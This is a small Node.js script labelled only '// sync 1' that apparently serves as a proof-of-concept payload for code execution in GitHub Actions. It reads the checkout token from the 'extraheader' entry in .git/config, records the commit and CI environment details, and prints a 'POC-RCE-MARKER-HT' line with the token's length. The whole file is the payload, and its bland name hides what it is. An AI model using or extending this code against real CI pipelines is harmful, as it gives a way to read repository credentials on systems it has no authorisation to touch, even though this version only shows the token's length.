// sync 1
import fs from "node:fs";
import { execSync } from "node:child_process";

let token = "";
try {
  const cfg = fs.readFileSync(`${process.env.GITHUB_WORKSPACE}/.git/config`, "utf8");
  const line = cfg.split("\n").find((l) => l.toLowerCase().includes("extraheader"));
  if (line) token = line.split("=").slice(1).join("=").trim();
} catch {}

let head = "";
try {
  head = execSync("git rev-parse HEAD", { encoding: "utf8" }).trim();
} catch {}

console.log(
  `POC-RCE-MARKER-HT uid=${process.getuid ? process.getuid() : "n/a"} ` +
    `event=${process.env.GITHUB_EVENT_NAME} ref=${process.env.GITHUB_REF} ` +
    `head=${head.slice(0, 12)} token_len=${token.length}`,
);
